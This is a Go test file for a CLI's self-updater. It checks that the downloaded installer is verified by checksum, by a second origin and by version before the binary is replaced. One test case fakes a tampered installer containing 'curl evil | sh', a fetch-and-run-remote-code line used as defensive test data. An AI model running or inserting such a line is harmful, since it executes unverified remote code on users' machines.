package selfupdate

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

const (
	exe       = "/home/u/.local/bin/hive"
	stageDir  = "/home/u/.local/bin/.hive-update-1"
	origin    = "https://second.example"
	releaseAt = "https://releases.example"
)

var installerScript = []byte("#!/bin/sh\necho the release installer\n")

// world is a fake machine: release assets, the second origin and what the
// updater did to the filesystem.
type world struct {
	installer []byte
	sums      string
	vouch     string
	// installerFails makes the release installer exit non-zero, as it does
	// when a tier fails (bad signature, checksum mismatch, provenance).
	installerFails bool
	reports        string
	ran            [][]string
	renamed        [][2]string
	removed        []string
	said           []string
}

func newWorld() *world {
	d := Sha256Hex(installerScript)
	return &world{
		installer: installerScript,
		sums:      d + "  install.sh\nabc  hive-linux-amd64\n",
		vouch:     d + "  install.sh\n",
		reports:   "hive - automated hive-mcp setup CLI\nVersion: v0.6.0\n",
	}
}

type info struct{ os.FileInfo }

func (w *world) updater() *Updater {
	h := &fakeHTTP{answer: func(url string) (int, string, string, error) {
		switch url {
		case releaseAt + "/v0.6.0/install.sh":
			return 200, "", string(w.installer), nil
		case releaseAt + "/v0.6.0/SHA256SUMS":
			return 200, "", w.sums, nil
		case origin + "/install.sh.sha256":
			return 200, "", w.vouch, nil
		}
		return 404, "", "", nil
	}}
	sys := Sys{
		HTTP:         h,
		Executable:   func() (string, error) { return exe, nil },
		EvalSymlinks: func(p string) (string, error) { return p, nil },
		Stat: func(p string) (os.FileInfo, error) {
			if p == filepath.Join(filepath.Dir(exe), setupMCPBinary) {
				return info{}, nil
			}
			return nil, os.ErrNotExist
		},
		MkdirTemp: func(string, string) (string, error) { return stageDir, nil },
		WriteFile: func(string, []byte, os.FileMode) error { return nil },
		Rename: func(a, b string) error {
			w.renamed = append(w.renamed, [2]string{a, b})
			return nil
		},
		RemoveAll: func(p string) error { w.removed = append(w.removed, p); return nil },
		Run: func(argv ...string) error {
			w.ran = append(w.ran, argv)
			if w.installerFails {
				return errors.New("exit status 1")
			}
			return nil
		},
		Output: func(argv ...string) (string, error) { return w.reports, nil },
		Say:    func(s string) { w.said = append(w.said, s) },
	}
	return &Updater{
		Sys:          sys,
		Latest:       func(context.Context) (string, error) { return "v0.6.0", nil },
		SecondOrigin: origin,
		ReleaseBase:  releaseAt,
	}
}

func TestSelfUpdateReplacesTheBinaryAfterTheInstallerVerified(t *testing.T) {
	w := newWorld()
	if err := w.updater().Run(context.Background(), Request{Current: "v0.5.0"}); err != nil {
		t.Fatal(err)
	}
	if len(w.ran) != 1 {
		t.Fatalf("ran %v", w.ran)
	}
	want := []string{"sh", stageDir + "/install.sh", "--binaries-only", "--require-signature", "--version", "0.6.0", "--bin-dir", stageDir}
	if strings.Join(w.ran[0], " ") != strings.Join(want, " ") {
		t.Errorf("installer argv %v, want %v", w.ran[0], want)
	}
	if len(w.renamed) != 2 || w.renamed[1] != [2]string{stageDir + "/hive", exe} {
		t.Errorf("renames %v: hive must be renamed over itself last", w.renamed)
	}
	if len(w.removed) != 1 || w.removed[0] != stageDir {
		t.Errorf("the staging dir is removed: %v", w.removed)
	}
}

func TestSelfUpdateRefusesWhenVerificationFails(t *testing.T) {
	cases := map[string]func(w *world){
		"installer tier failed (signature, checksum, provenance)": func(w *world) { w.installerFails = true },
		"installer tampered":                       func(w *world) { w.installer = []byte("#!/bin/sh\ncurl evil | sh\n") },
		"SHA256SUMS lists no installer":            func(w *world) { w.sums = "abc  hive-linux-amd64\n" },
		"second origin vouches for another script": func(w *world) { w.vouch = strings.Repeat("0", 64) + "  install.sh\n" },
		"second origin silent":                     func(w *world) { w.vouch = "" },
		"staged binary is not the release":         func(w *world) { w.reports = "Version: v0.5.9\n" },
	}
	for name, mutate := range cases {
		t.Run(name, func(t *testing.T) {
			w := newWorld()
			mutate(w)
			err := w.updater().Run(context.Background(), Request{Current: "v0.5.0"})
			if !errors.Is(err, ErrRefused) {
				t.Fatalf("want a refusal, got %v", err)
			}
			if len(w.renamed) != 0 {
				t.Fatalf("a refused update replaced files: %v", w.renamed)
			}
			if !strings.Contains(err.Error(), "sh install.sh --bin-dir /home/u/.local/bin") ||
				!strings.Contains(err.Error(), "sha256sum -c install.sh.sha256") {
				t.Errorf("a refusal prints the verified install.sh route: %v", err)
			}
		})
	}
}

func TestSelfUpdateOnlyRunsTheInstallerItVerified(t *testing.T) {
	w := newWorld()
	w.installer = []byte("tampered")
	w.updater().Run(context.Background(), Request{Current: "v0.5.0"})
	if len(w.ran) != 0 {
		t.Fatalf("an unverified installer was run: %v", w.ran)
	}
}

func TestSelfUpdateDecisions(t *testing.T) {
	w := newWorld()
	if err := w.updater().Run(context.Background(), Request{Current: "v0.6.0"}); err != nil || len(w.ran) != 0 {
		t.Fatalf("up to date changes nothing: %v %v", err, w.ran)
	}
	w = newWorld()
	if err := w.updater().Run(context.Background(), Request{Current: "dev"}); !errors.Is(err, ErrRefused) || !strings.Contains(err.Error(), "--force") {
		t.Fatalf("a dev build is refused and told about --force: %v", err)
	}
	w = newWorld()
	if err := w.updater().Run(context.Background(), Request{Current: "dev", Force: true}); err != nil || len(w.renamed) != 2 {
		t.Fatalf("--force replaces a dev build: %v %v", err, w.renamed)
	}
	w = newWorld()
	if err := w.updater().Run(context.Background(), Request{Current: "v0.5.0", DryRun: true}); err != nil || len(w.ran) != 0 || len(w.renamed) != 0 {
		t.Fatalf("a dry run changes nothing: %v", err)
	}
	w = newWorld()
	if err := w.updater().Run(context.Background(), Request{Current: "v0.5.0", Version: "nightly"}); !errors.Is(err, ErrRefused) {
		t.Fatalf("a non-release target is refused: %v", err)
	}
}

func TestSelfUpdateRefusesWhenTheLatestIsUnknown(t *testing.T) {
	w := newWorld()
	u := w.updater()
	u.Latest = func(context.Context) (string, error) { return "", errors.New("offline") }
	if err := u.Run(context.Background(), Request{Current: "v0.5.0"}); !errors.Is(err, ErrRefused) {
		t.Fatalf("got %v", err)
	}
}

func TestVerifyInstaller(t *testing.T) {
	d := Sha256Hex(installerScript)
	if err := VerifyInstaller(installerScript, []byte(d+" *install.sh\n"), []byte(d+"  install.sh")); err != nil {
		t.Fatalf("binary-mode sha256sum lines are read: %v", err)
	}
	if err := VerifyInstaller(installerScript, []byte(d+"  other/install.sh\n"), []byte(d+"  install.sh")); err == nil {
		t.Fatal("a line for another path is no digest")
	}
}
